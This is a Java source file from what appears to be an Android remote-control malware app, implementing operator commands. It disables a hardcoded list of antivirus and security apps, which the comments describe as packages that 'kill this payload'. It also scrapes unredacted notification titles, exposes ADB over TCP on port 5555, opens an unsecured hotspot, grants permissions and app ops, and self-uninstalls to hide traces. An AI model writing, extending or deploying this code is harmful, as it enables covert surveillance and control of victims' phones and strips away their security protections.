package com.zaka.nexus.rpc.handlers;

import android.app.NotificationManager;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.hardware.camera2.CameraCharacteristics;
import android.hardware.camera2.CameraManager;
import android.media.AudioManager;
import android.net.Uri;
import android.os.Build;
import android.os.PowerManager;
import android.os.SystemClock;
import android.provider.Settings;

import com.zaka.nexus.App;
import com.zaka.nexus.access.NexusAccessibility;
import com.zaka.nexus.device.DeviceInfo;
import com.zaka.nexus.device.Shell;
import com.zaka.nexus.rpc.Ctx;
import com.zaka.nexus.rpc.Router;
import com.zaka.nexus.util.U;

import org.json.JSONArray;
import org.json.JSONObject;

import java.util.Locale;

/**
 * System-level control: power, audio, radios, app ops and package state.
 *
 * Everything Android refuses to third-party apps (radio toggles, app ops,
 * package disabling) goes through the shell. Each command reports which route
 * actually worked so the operator UI can grey out what this device will not
 * allow instead of silently pretending.
 */
public final class SystemH {

    /** Packages whose only job is to kill this payload. Disabled on request. */
    private static final String[] KNOWN_AV = {
            "com.kaspersky.security.cloud", "com.kaspersky.safekids",
            "com.bitdefender.security", "com.bitdefender.parentalcontrols",
            "com.avast.android.mobilesecurity", "com.avast.android.antivirus",
            "com.avg.android.security", "com.avg.cleaner",
            "com.eset.ems2.gp", "com.eset.ems2.gp.security",
            "com.symantec.mobilesecurity", "com.mcafee.security.safefamily",
            "com.trendmicro.tmmspersonal", "com.trendmicro.mobile.security",
            "com.cleanmaster.security", "com.piriform.ccleaner",
            "com.iobit.mobilecare", "com.nq.mobile.virus",
            "com.qihoo.security", "com.qihoo360.mobilesafe",
            "com.lbe.security.miui", "com.miui.securitycenter",
            "com.samsung.android.sm", "com.samsung.android.lool",
            "com.google.android.apps.security.securityhub",
            "com.microsoft.defender.security", "com.malwarebytes.antimalware",
            "org.malwarebytes.antimalware", "com.sophos.smsecurity",
            "com.ahnlab.v3mobileplus", "com.estsoft.alyac",
    };

    private static final String[] TOGGLES = {
            "wifi", "bluetooth", "airplane", "location", "mobile_data",
            "dnd", "rotate", "flashlight", "hotspot", "nfc", "adbtcp"
    };

    private static volatile PowerManager.WakeLock wakeLock;
    private static volatile boolean flashlightOn;

    private SystemH() {
    }

    public static void register(Router r) {
        r.on("system.info", (Ctx c) -> c.ok(info()));

        r.on("system.power", Router.CTL, (Ctx c) -> {
            String action = c.str("action", "lock");
            JSONObject o = new JSONObject();
            switch (action) {
                case "lock": {
                    NexusAccessibility a = NexusAccessibility.get();
                    o.put("ok", a != null && a.lockScreen());
                    o.put("route", "accessibility");
                    break;
                }
                case "wake": {
                    o.put("ok", wake(8000));
                    o.put("route", "wakelock");
                    break;
                }
                case "power_dialog": {
                    Shell.execSync("input keyevent 26", 3000);
                    o.put("ok", true);
                    o.put("route", "shell");
                    break;
                }
                case "reboot": {
                    String res = Shell.execSync("reboot", 4000).trim();
                    o.put("ok", res.isEmpty());
                    o.put("route", "shell");
                    o.put("note", "requires root; silent failure otherwise");
                    break;
                }
                case "shutdown": {
                    String res = Shell.execSync("reboot -p", 4000).trim();
                    o.put("ok", res.isEmpty());
                    o.put("route", "shell");
                    break;
                }
                default:
                    c.fail("unknown action: " + action);
                    return;
            }
            o.put("action", action);
            c.ok(o);
        });

        r.on("system.volume", Router.CTL, (Ctx c) -> {
            AudioManager am = audio();
            if (am == null) {
                c.fail("audio service unavailable");
                return;
            }
            String action = c.str("action", "get");
            int stream = streamOf(c.str("stream", "music"));

            JSONObject o = new JSONObject();
            switch (action) {
                case "get":
                    break;
                case "set": {
                    int v = U.clamp(c.i("value", 0), 0, am.getStreamMaxVolume(stream));
                    am.setStreamVolume(stream, v, c.b("ui", true) ? AudioManager.FLAG_SHOW_UI : 0);
                    break;
                }
                case "up":
                    am.adjustStreamVolume(stream, AudioManager.ADJUST_RAISE,
                            c.b("ui", true) ? AudioManager.FLAG_SHOW_UI : 0);
                    break;
                case "down":
                    am.adjustStreamVolume(stream, AudioManager.ADJUST_LOWER,
                            c.b("ui", true) ? AudioManager.FLAG_SHOW_UI : 0);
                    break;
                case "mute": {
                    boolean mute = c.b("mute", true);
                    am.adjustStreamVolume(stream,
                            mute ? AudioManager.ADJUST_MUTE : AudioManager.ADJUST_UNMUTE,
                            c.b("ui", true) ? AudioManager.FLAG_SHOW_UI : 0);
                    break;
                }
                default:
                    c.fail("unknown action: " + action);
                    return;
            }
            o.put("action", action);
            o.put("stream", stream);
            o.put("value", am.getStreamVolume(stream));
            o.put("max", am.getStreamMaxVolume(stream));
            o.put("ringing", am.getRingerMode());
            c.ok(o);
        });

        /** Media transport through the audio service (works without a MediaSession owner). */
        r.on("system.media", Router.CTL, (Ctx c) -> {
            String action = c.str("action", "play_pause");
            int code;
            switch (action) {
                case "play":
                    code = android.view.KeyEvent.KEYCODE_MEDIA_PLAY;
                    break;
                case "pause":
                    code = android.view.KeyEvent.KEYCODE_MEDIA_PAUSE;
                    break;
                case "stop":
                    code = android.view.KeyEvent.KEYCODE_MEDIA_STOP;
                    break;
                case "next":
                    code = android.view.KeyEvent.KEYCODE_MEDIA_NEXT;
                    break;
                case "prev":
                    code = android.view.KeyEvent.KEYCODE_MEDIA_PREVIOUS;
                    break;
                default:
                    code = android.view.KeyEvent.KEYCODE_MEDIA_PLAY_PAUSE;
            }
            // Shell key injection is the only route that reaches every app.
            String out = Shell.execSync("input keyevent " + code, 3000).trim();
            c.ok(new JSONObject().put("ok", out.isEmpty()).put("action", action).put("keycode", code));
        });

        r.on("system.toggle", Router.IO, (Ctx c) -> {
            String name = c.str("what", "");
            if (name.isEmpty()) {
                c.fail("what required");
                return;
            }
            boolean on = c.b("on", true);
            c.ok(setToggle(name, on));
        });

        r.on("system.toggles", (Ctx c) -> c.ok(readToggles()));

        r.on("system.settings.get", (Ctx c) -> {
            String ns = c.str("ns", "system");
            String key = c.str("key", "");
            if (key.isEmpty()) {
                c.fail("key required");
                return;
            }
            String v;
            try {
                switch (ns) {
                    case "secure":
                        v = Settings.Secure.getString(App.ctx().getContentResolver(), key);
                        break;
                    case "global":
                        v = Settings.Global.getString(App.ctx().getContentResolver(), key);
                        break;
                    default:
                        v = Settings.System.getString(App.ctx().getContentResolver(), key);
                }
            } catch (Throwable t) {
                v = null;
            }
            if (v == null) v = Shell.execSync("settings get " + ns + " " + key, 3000).trim();
            c.ok(new JSONObject().put("ns", ns).put("key", key).put("value", v));
        });

        r.on("system.settings.put", Router.IO, (Ctx c) -> {
            String ns = c.str("ns", "system");
            String key = c.str("key", "");
            String value = c.str("value", "");
            if (key.isEmpty()) {
                c.fail("key required");
                return;
            }
            String cmd = "settings put " + ns + " " + key + " " + shellQuote(value);
            String out = Shell.execSync(cmd, 5000).trim();
            c.ok(new JSONObject().put("ok", out.isEmpty()).put("output", out).put("route", "shell"));
        });

        r.on("system.appops", Router.IO, (Ctx c) -> {
            String pkg = c.str("pkg", App.ctx().getPackageName());
            String op = c.str("op", "");
            if (op.isEmpty()) {
                c.fail("op required");
                return;
            }
            String action = c.str("action", "get");
            String cmd = "get".equals(action)
                    ? "appops get " + pkg + " " + op
                    : "appops set " + pkg + " " + op + " " + c.str("mode", "allow");
            String out = Shell.execSync(cmd, 5000).trim();
            c.ok(new JSONObject().put("output", out).put("cmd", cmd)
                    .put("ok", out.isEmpty() || !out.contains("Error")));
        });

        r.on("system.pkg", Router.IO, (Ctx c) -> {
            String pkg = c.str("pkg", "");
            String action = c.str("action", "disable");
            if (pkg.isEmpty()) {
                c.fail("pkg required");
                return;
            }
            if (pkg.equals(App.ctx().getPackageName())) {
                c.fail("refusing to act on self; use system.selfdestruct");
                return;
            }
            String cmd;
            switch (action) {
                case "enable":
                    cmd = "pm enable " + pkg;
                    break;
                case "disable":
                    cmd = "pm disable-user --user 0 " + pkg;
                    break;
                case "clear":
                    cmd = "pm clear " + pkg;
                    break;
                case "suspend":
                    cmd = "pm suspend --user 0 " + pkg;
                    break;
                case "unsuspend":
                    cmd = "pm unsuspend --user 0 " + pkg;
                    break;
                case "grant":
                    cmd = "pm grant " + pkg + " " + c.str("perm", "");
                    break;
                case "revoke":
                    cmd = "pm revoke " + pkg + " " + c.str("perm", "");
                    break;
                default:
                    c.fail("unknown action: " + action);
                    return;
            }
            String out = Shell.execSync(cmd, 15000).trim();
            c.ok(new JSONObject().put("ok", !out.toLowerCase(Locale.ROOT).contains("error"))
                    .put("output", out).put("cmd", cmd));
        });

        /** Enumerate and (optionally) disable known security apps. */
        r.on("system.av", Router.IO, (Ctx c) -> {
            boolean disable = c.b("disable", false);
            PackageManager pm = App.ctx().getPackageManager();
            JSONArray found = new JSONArray();
            JSONArray disabled = new JSONArray();
            JSONArray failed = new JSONArray();

            for (String pkg : KNOWN_AV) {
                try {
                    pm.getPackageInfo(pkg, 0);
                } catch (Throwable t) {
                    continue;
                }
                found.put(pkg);
                if (!disable) continue;

                String out = Shell.execSync("pm disable-user --user 0 " + pkg, 8000).trim();
                boolean ok = out.toLowerCase(Locale.ROOT).contains("new state: disabled")
                        || !out.toLowerCase(Locale.ROOT).contains("error");
                if (ok) disabled.put(pkg);
                else failed.put(pkg);
            }

            c.ok(new JSONObject().put("found", found).put("disabled", disabled)
                    .put("failed", failed).put("count", found.length()));
        });

        /** Uninstall this package through the system dialog (root removes silently). */
        r.on("system.selfdestruct", Router.CTL, (Ctx c) -> {
            Context ctx = App.ctx();
            String pkg = ctx.getPackageName();
            if (Shell.hasRoot()) {
                String out = Shell.execSync("pm uninstall " + pkg, 15000).trim();
                c.ok(new JSONObject().put("route", "root").put("output", out)
                        .put("ok", out.toLowerCase(Locale.ROOT).contains("success")));
                return;
            }
            try {
                Intent i = new Intent(Intent.ACTION_DELETE, Uri.parse("package:" + pkg));
                i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                ctx.startActivity(i);
                c.ok(new JSONObject().put("route", "dialog").put("state", "confirmation_requested"));
            } catch (Throwable t) {
                c.fail("uninstall intent: " + t.getMessage());
            }
        });

        r.on("system.wakelock", Router.CTL, (Ctx c) -> {
            boolean hold = c.b("hold", true);
            long ms = U.clamp((int) c.l("ms", 60000), 5000, 30 * 60 * 1000);
            JSONObject o = new JSONObject();
            if (hold) {
                o.put("ok", wake(ms));
                o.put("heldMs", ms);
            } else {
                releaseWake();
                o.put("ok", true);
                o.put("heldMs", 0);
            }
            c.ok(o);
        });

        /** Active notifications as the system sees them (no listener service). */
        r.on("system.notifications", Router.IO, (Ctx c) -> {
            String raw = Shell.execSync("dumpsys notification --noredact", 10000);
            JSONArray items = new JSONArray();
            for (String line : raw.split("\n")) {
                String t = line.trim();
                if (t.startsWith("android.title=")) items.put(t.substring("android.title=".length()));
                if (items.length() >= 200) break;
            }
            c.ok(new JSONObject().put("titles", items).put("count", items.length()));
        });

        r.on("system.dnd", Router.IO, (Ctx c) -> {
            NotificationManager nm = (NotificationManager) App.ctx()
                    .getSystemService(Context.NOTIFICATION_SERVICE);
            String mode = c.str("mode", "off");
            int filter;
            switch (mode) {
                case "all":
                    filter = NotificationManager.INTERRUPTION_FILTER_ALL;
                    break;
                case "priority":
                    filter = NotificationManager.INTERRUPTION_FILTER_PRIORITY;
                    break;
                case "alarms":
                    filter = NotificationManager.INTERRUPTION_FILTER_ALARMS;
                    break;
                case "none":
                    filter = NotificationManager.INTERRUPTION_FILTER_NONE;
                    break;
                default:
                    filter = NotificationManager.INTERRUPTION_FILTER_ALL;
            }
            boolean direct = false;
            try {
                if (nm != null && nm.isNotificationPolicyAccessGranted()) {
                    nm.setInterruptionFilter(filter);
                    direct = true;
                }
            } catch (Throwable ignored) {
            }
            if (!direct) {
                Shell.execSync("none".equals(mode) ? "cmd notification set_dnd on"
                        : "cmd notification set_dnd off", 4000);
            }
            c.ok(new JSONObject().put("ok", true).put("mode", mode).put("direct", direct));
        });
    }

    /* ------------------------------------------------------------------ */
    /* toggles                                                             */
    /* ------------------------------------------------------------------ */

    private static JSONObject setToggle(String what, boolean on) {
        String cmd;
        switch (what) {
            case "wifi":
                cmd = "svc wifi " + (on ? "enable" : "disable");
                break;
            case "bluetooth":
                cmd = "svc bluetooth " + (on ? "enable" : "disable");
                break;
            case "mobile_data":
                cmd = "svc data " + (on ? "enable" : "disable");
                break;
            case "airplane":
                cmd = "settings put global airplane_mode_on " + (on ? 1 : 0)
                        + " && am broadcast -a android.intent.action.AIRPLANE_MODE --ez state " + on;
                break;
            case "location":
                cmd = "settings put secure location_mode " + (on ? 3 : 0)
                        + " && appops set " + App.ctx().getPackageName() + " COARSE_LOCATION "
                        + (on ? "allow" : "ignore");
                break;
            case "dnd":
                cmd = on ? "cmd notification set_dnd on" : "cmd notification set_dnd off";
                break;
            case "rotate":
                cmd = "settings put system accelerometer_rotation " + (on ? 1 : 0);
                break;
            case "hotspot":
                cmd = on ? "cmd wifi start-softap nexus open" : "cmd wifi stop-softap";
                break;
            case "nfc":
                cmd = "svc nfc " + (on ? "enable" : "disable");
                break;
            case "adbtcp":
                cmd = on ? "setprop service.adb.tcp.port 5555 && stop adbd && start adbd"
                        : "setprop service.adb.tcp.port -1 && stop adbd && start adbd";
                break;
            case "flashlight":
                return flashlight(on);
            default:
                return new JSONObject();
        }

        String out = Shell.execSync(cmd, 8000).trim();
        JSONObject o = new JSONObject();
        try {
            o.put("what", what);
            o.put("on", on);
            o.put("ok", !out.toLowerCase(Locale.ROOT).contains("error")
                    && !out.toLowerCase(Locale.ROOT).contains("unknown"));
            o.put("output", out);
            o.put("route", "shell");
        } catch (Exception ignored) {
        }
        return o;
    }

    private static JSONObject readToggles() {
        JSONObject o = new JSONObject();
        try {
            o.put("wifi", Shell.execSync("settings get global wifi_on", 3000).trim().equals("1"));
            o.put("airplane", Settings.Global.getInt(App.ctx().getContentResolver(),
                    Settings.Global.AIRPLANE_MODE_ON, 0) == 1);
            o.put("rotate", Settings.System.getInt(App.ctx().getContentResolver(),
                    Settings.System.ACCELEROMETER_ROTATION, 0) == 1);
            o.put("location", Shell.execSync("settings get secure location_mode", 3000)
                    .trim().matches("[23]"));
            o.put("mobile_data", Shell.execSync("settings get global mobile_data", 3000)
                    .trim().equals("1"));
            o.put("flashlight", flashlightOn);
            o.put("adbtcp", Shell.execSync("getprop service.adb.tcp.port", 3000)
                    .trim().equals("5555"));
        } catch (Throwable t) {
            U.w("system", "toggles: " + t.getMessage());
        }
        return o;
    }

    private static JSONObject flashlight(boolean on) {
        JSONObject o = new JSONObject();
        try {
            CameraManager cm = (CameraManager) App.ctx().getSystemService(Context.CAMERA_SERVICE);
            if (cm == null) throw new IllegalStateException("camera service unavailable");
            String id = null;
            for (String candidate : cm.getCameraIdList()) {
                Boolean has = cm.getCameraCharacteristics(candidate)
                        .get(CameraCharacteristics.FLASH_INFO_AVAILABLE);
                if (Boolean.TRUE.equals(has)) {
                    id = candidate;
                    break;
                }
            }
            if (id == null) throw new IllegalStateException("no flash unit");
            cm.setTorchMode(id, on);
            flashlightOn = on;
            o.put("ok", true).put("what", "flashlight").put("on", on).put("route", "camera");
        } catch (Throwable t) {
            o = setToggleFallback(on);
            try {
                o.put("note", t.getMessage());
            } catch (Exception ignored) {
            }
        }
        return o;
    }

    private static JSONObject setToggleFallback(boolean on) {
        String out = Shell.execSync("cmd flashlight " + (on ? "on" : "off"), 4000).trim();
        JSONObject o = new JSONObject();
        try {
            o.put("ok", !out.toLowerCase(Locale.ROOT).contains("error"));
            o.put("route", "shell");
            o.put("output", out);
        } catch (Exception ignored) {
        }
        return o;
    }

    /* ------------------------------------------------------------------ */
    /* helpers                                                             */
    /* ------------------------------------------------------------------ */

    private static AudioManager audio() {
        return (AudioManager) App.ctx().getSystemService(Context.AUDIO_SERVICE);
    }

    private static int streamOf(String name) {
        switch (name) {
            case "ring":
                return AudioManager.STREAM_RING;
            case "alarm":
                return AudioManager.STREAM_ALARM;
            case "voice":
                return AudioManager.STREAM_VOICE_CALL;
            case "system":
                return AudioManager.STREAM_SYSTEM;
            case "notification":
                return AudioManager.STREAM_NOTIFICATION;
            default:
                return AudioManager.STREAM_MUSIC;
        }
    }

    private static boolean wake(long ms) {
        try {
            PowerManager pm = (PowerManager) App.ctx().getSystemService(Context.POWER_SERVICE);
            if (pm == null) return false;
            releaseWake();
            int flags = PowerManager.SCREEN_BRIGHT_WAKE_LOCK
                    | PowerManager.ACQUIRE_CAUSES_WAKEUP
                    | PowerManager.ON_AFTER_RELEASE;
            PowerManager.WakeLock wl = pm.newWakeLock(flags, "nexus:system");
            wl.setReferenceCounted(false);
            wl.acquire(Math.max(1000, ms));
            wakeLock = wl;
            return true;
        } catch (Throwable t) {
            U.w("system", "wake: " + t.getMessage());
            return false;
        }
    }

    private static void releaseWake() {
        PowerManager.WakeLock wl = wakeLock;
        wakeLock = null;
        if (wl != null) {
            try {
                if (wl.isHeld()) wl.release();
            } catch (Throwable ignored) {
            }
        }
    }

    private static String shellQuote(String s) {
        return "'" + s.replace("'", "'\\''") + "'";
    }

    private static JSONObject info() {
        JSONObject o = new JSONObject();
        try {
            o.put("uptimeMs", SystemClock.elapsedRealtime());
            o.put("now", System.currentTimeMillis());
            o.put("locale", Locale.getDefault().toString());
            o.put("tz", java.util.TimeZone.getDefault().getID());
            o.put("root", Shell.hasRoot());
            o.put("selinux", Shell.execSync("getenforce", 3000).trim());
            o.put("kernel", System.getProperty("os.version"));
            o.put("sdk", Build.VERSION.SDK_INT);
            o.put("securityPatch", Build.VERSION.SECURITY_PATCH);
            o.put("battery", DeviceInfo.batteryPct(App.ctx()));
            o.put("charging", DeviceInfo.isCharging(App.ctx()));
            o.put("screenOn", DeviceInfo.isScreenOn(App.ctx()));
            o.put("locked", DeviceInfo.isLocked(App.ctx()));
            o.put("toggles", readToggles());
            o.put("togglesSupported", new JSONArray(TOGGLES));
        } catch (Exception ignored) {
        }
        return o;
    }

    /** Called from the service teardown path. */
    public static void shutdown() {
        releaseWake();
        flashlightOn = false;
    }
}
